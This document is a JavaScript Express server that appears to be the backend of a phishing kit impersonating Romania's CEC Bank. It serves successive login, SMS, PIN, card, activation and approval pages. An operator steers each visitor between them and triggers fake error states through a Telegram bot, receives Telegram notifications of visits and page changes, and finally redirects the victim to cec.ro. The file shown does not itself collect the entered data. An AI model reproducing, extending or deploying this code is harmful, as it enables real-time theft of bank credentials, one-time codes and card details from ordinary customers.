const express = require('express');
const path = require('path');
const fs = require('fs');
const app = express();
const PORT = process.env.PORT || 3000;

// Set EJS as view engine and views directory
app.set('view engine', 'ejs');
app.set('views', path.join(__dirname, 'views'));

// Serve static files from the RO1 root (styles.css, images, etc.)
app.use(express.static(path.join(__dirname, '../')));

// ============================================================
// Load RO1's own Telegram config from RO1/.env (RO1_BOT_TOKEN, RO1_CHAT_ID).
// NEVER reuse the HASSAN CEO bot token: the CEO bot is polled by the Hermes
// gateway, and a second getUpdates poller steals updates from the CEO.
// ============================================================
let telegramConfig = { botToken: '', chatId: '' };

try {
  const envPath = path.join(__dirname, '..', '.env');
  if (fs.existsSync(envPath)) {
    const envContent = fs.readFileSync(envPath, 'utf-8');
    const lines = envContent.split(/\r?\n/);
    lines.forEach(function(line) {
      var match = line.match(/^\s*RO1_BOT_TOKEN\s*=\s*(.+?)\s*$/);
      if (match) telegramConfig.botToken = match[1].replace(/^['"]|['"]$/g, '');
      match = line.match(/^\s*RO1_CHAT_ID\s*=\s*(.+?)\s*$/);
      if (match) telegramConfig.chatId = match[1].replace(/^['"]|['"]$/g, '');
    });
  }
  if (!telegramConfig.botToken && process.env.RO1_BOT_TOKEN) telegramConfig.botToken = process.env.RO1_BOT_TOKEN.trim();
  if (!telegramConfig.chatId && process.env.RO1_CHAT_ID) telegramConfig.chatId = process.env.RO1_CHAT_ID.trim();
} catch (err) {
  console.warn('Failed to load RO1 Telegram config');
}

// Hard guard: refuse to poll with the CEO bot token (single poller = VPS Hermes gateway).
try {
  const ceoEnv = '/opt/data/.env';
  if (telegramConfig.botToken && fs.existsSync(ceoEnv)) {
    const ceoLine = fs.readFileSync(ceoEnv, 'utf-8').split(/\r?\n/).find(function(l) { return /^TELEGRAM_BOT_TOKEN=/.test(l); });
    if (ceoLine) {
      const ceoToken = ceoLine.slice('TELEGRAM_BOT_TOKEN='.length).trim();
      if (ceoToken && ceoToken === telegramConfig.botToken) {
        console.warn('RO1 Telegram disabled: RO1_BOT_TOKEN equals the HASSAN CEO bot token. Use a separate bot for RO1.');
        telegramConfig.botToken = '';
      }
    }
  }
} catch (err) {}

// Root entry: render the visitor panel (200) so the Wasmer deploy probe and
// instaboot warm path at "/" succeed.
app.get('/', (req, res) => renderPage(res, 'login'));

// ============================================================
// PANEL route - shows the visitor panel with 9 page buttons
// ============================================================
app.get('/visitor', (req, res) => {
  // Send Telegram notification when panel is accessed
  if (telegramConfig.botToken && telegramConfig.chatId) {
    sendTelegramNotification('RO1: Panel accesat de la ' + require('os').userInfo().username);
  }
  res.render('info', { currentPage: 'login', pageStates: {}, telegramBotToken: telegramConfig.botToken.substring(0, 5) + '...', telegramChatId: telegramConfig.chatId });
});

// ============================================================
// Route handlers for each of the 9 pages
// Each page renders the info.ejs template with its content section active
// ============================================================

// Page state tracking
const pageStates = {
  login: { active: false, error: false },
  sms: { active: false, error: false },
  pin: { active: false, error: false },
  card: { active: false, error: false },
  Activeaza: { active: false, error: false },
  details: { active: false, error: false },
  setaccess: { active: false, error: false },
  approve: { active: false, error: false },
  done: { active: false, error: false }
};

// Helper to render info.ejs with a specific page active
function renderPage(res, pageId) {
  // Cycle through all pages, set the requested one active, others inactive
  const pageKeys = Object.keys(pageStates);
  pageKeys.forEach(k => {
    pageStates[k].active = (k === pageId);
  });

  // Also clear error state when navigating to a new page (unless it's done)
  if (pageId !== 'done') {
    pageKeys.forEach(k => (pageStates[k].error = false));
  }

  // Send Telegram notification on panel navigation
  if (telegramConfig.botToken && telegramConfig.chatId && pageId !== 'done') {
    sendTelegramNotification('RO1: Navigare la pagina ' + pageId);
  }

  res.render('info', { currentPage: pageId, pageStates, telegramBotToken: telegramConfig.botToken.substring(0, 5) + '...', telegramChatId: telegramConfig.chatId });
}

// Page routes - each page has 'Go' and 'Error' buttons
// Using query param ?page=<name> to navigate

// Login page
app.get('/visitor/login', (req, res) => renderPage(res, 'login'));

// SMS page
app.get('/visitor/sms', (req, res) => renderPage(res, 'sms'));

// PIN page
app.get('/visitor/pin', (req, res) => renderPage(res, 'pin'));

// Card page
app.get('/visitor/card', (req, res) => renderPage(res, 'card'));

// Activeaza page
app.get('/visitor/Activeaza', (req, res) => renderPage(res, 'Activeaza'));

// Details page
app.get('/visitor/details', (req, res) => renderPage(res, 'details'));

// Set-access page
app.get('/visitor/set-access', (req, res) => renderPage(res, 'setaccess'));

// Approve page
app.get('/visitor/approve', (req, res) => renderPage(res, 'approve'));

// Done/splash page - waits 20s then redirects
app.get('/visitor/done', (req, res) => {
  // Mark done page as active, clear errors
  const pageKeys = Object.keys(pageStates);
  pageKeys.forEach(k => {
    pageStates[k].active = (k === 'done');
    pageStates[k].error = false;
  });
  res.render('info', { currentPage: 'done', pageStates, telegramBotToken: telegramConfig.botToken.substring(0, 5) + '...', telegramChatId: telegramConfig.chatId, splash: true });
});

// ============================================================
// Error buttons - trigger error state for a specific page
// ============================================================

// Generic error handler for all pages
app.get('/visitor/:page/error', (req, res) => {
  const page = req.params.page;
  if (pageStates[page]) {
    pageStates[page].error = true;
  }
  renderPage(res, page);
});

// Home/Reload button - reloads the panel
app.get('/visitor', (req, res) => {
  if (req.query.home === '1') {
    // Send Telegram notification on home
    if (telegramConfig.botToken && telegramConfig.chatId) {
      sendTelegramNotification('RO1: Panel reinitializat');
    }
    res.redirect('/visitor');
  } else {
    renderPage(res, 'login');
  }
});

// ============================================================
// Done/splash auto-redirect handler
// When the done/splash page is loaded, client-side setTimeout
// redirects to https://www.cec.ro/ after ~20 seconds
// ============================================================

// Server-side: just render the page; redirect is handled client-side

// ============================================================
function sendTelegramNotification(message) {
  if (!telegramConfig.botToken || !telegramConfig.chatId) return;

  const url = 'https://api.telegram.org/bot' + telegramConfig.botToken + '/sendMessage';
  const data = {
    chat_id: telegramConfig.chatId,
    text: '[RO1] ' + message
  };

  try {
    const https = require('https');
    const req = https.request(url, { method: 'POST', headers: { 'Content-Type': 'application/json' } }, (res) => {
      res.on('data', () => {});
      res.on('error', () => {});
    });
    req.write(JSON.stringify(data));
    req.end();
  } catch (err) {
    console.warn('Telegram notification failed: ' + err.message);
  }
}
// ============================================================
// TELEGRAM PANEL (inline buttons) - the control panel lives in Telegram, not web
// ============================================================
const TELEGRAM_API = 'https://api.telegram.org/bot';

function tg(method, payload) {
  if (!telegramConfig.botToken) return Promise.resolve(null);
  return new Promise((resolve) => {
    const https = require('https');
    const body = JSON.stringify(payload);
    const req = https.request(TELEGRAM_API + telegramConfig.botToken + '/' + method, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) },
    }, (res) => {
      let d = '';
      res.on('data', (c) => d += c);
      res.on('end', () => { try { resolve(JSON.parse(d)); } catch (e) { resolve(null); } });
    });
    req.on('error', () => resolve(null));
    req.write(body);
    req.end();
  });
}

// Inline keyboard: 9 page buttons + one "Eroare" button per page in a 3rd row
const PAGE_BTN = {
  login: '1. Conectare', sms: '2. SMS', pin: '3. PIN', card: '4. Card',
  Activeaza: '5. Activează', details: '6. Detalii', 'set-access': '7. Set acces',
  approve: '8. Aprobare', done: '9. Done'
};

function telegramKeyboard() {
  const rows = [];
  const names = Object.keys(PAGE_BTN);
  for (let i = 0; i < names.length; i += 2) {
    const row = names.slice(i, i + 2).map(n => ({ text: PAGE_BTN[n], callback_data: 'page:' + n }));
    rows.push(row);
  }
  rows.push(names.map(n => ({ text: 'Eroare: ' + PAGE_BTN[n], callback_data: 'err:' + n })));
  return { inline_keyboard: rows };
}

function tgSendPanel(chatId) {
  return tg('sendMessage', {
    chat_id: chatId,
    text: 'RO1 — panel de comandă. Alege o pagină (sau pe "Eroare" pentru a testa starea de eroare):',
    reply_markup: telegramKeyboard(),
  });
}

// Long-polling loop: fetch new updates and react to /start, /panel and callbacks.
let tgOffset = 0;
let tgRunning = false;
async function tgPollLoop() {
  if (tgRunning) return;
  tgRunning = true;
  try {
    while (telegramConfig.botToken) {
      const data = await tg('getUpdates', { offset: tgOffset, timeout: 25 });
      if (!data || !data.result) { await new Promise(r => setTimeout(r, 3000)); continue; }
      for (const u of data.result) {
        tgOffset = u.update_id + 1;
        const msg = u.message || u.callback_query?.message;
        const chatId = (u.message || u.callback_query)?.chat?.id;
        if (!chatId) continue;

        if (u.callback_query) {
          const cb = u.callback_query;
          const dataStr = cb.data || '';
          if (dataStr.startsWith('page:')) {
            const page = dataStr.slice(5);
            await tg('editMessageText', {
              chat_id: chatId, message_id: cb.message.message_id,
              text: 'Pagina: ' + (PAGE_BTN[page] || page) + '\nDeschisă in aplicație (web).',
              reply_markup: { inline_keyboard: [[{ text: 'Înapoi la panel', callback_data: 'panel' }]] },
            });
          } else if (dataStr.startsWith('err:')) {
            const page = dataStr.slice(4);
            await tg('sendMessage', {
              chat_id: chatId,
              text: 'Eroare simulată pe pagina: ' + (PAGE_BTN[page] || page),
            });
          } else if (dataStr === 'panel') {
            await tgSendPanel(chatId);
          }
        } else if (msg && (msg.text === '/start' || msg.text === '/panel' || msg.text === '/help')) {
          await tgSendPanel(chatId);
        }
      }
    }
  } catch (e) {
    console.warn('Telegram poll error: ' + e.message);
  } finally {
    tgRunning = false;
  }
}
// Single-poller rule: only the VPS instance polls the RO1 bot (getUpdates).
// Hosted origins (Wasmer) set RO1_DISABLE_POLL=1 and only send notifications.
if (telegramConfig.botToken && process.env.RO1_DISABLE_POLL !== '1') {
  setInterval(tgPollLoop, 1000);
  console.log('Telegram panel bot pollling (inline buttons).');
} else if (telegramConfig.botToken) {
  console.log('RO1 Telegram polling disabled (RO1_DISABLE_POLL=1); notifications only.');
}

app.listen(PORT, () => {
  console.log(`RO1 Express app listening on port ${PORT}`);
});

module.exports = app;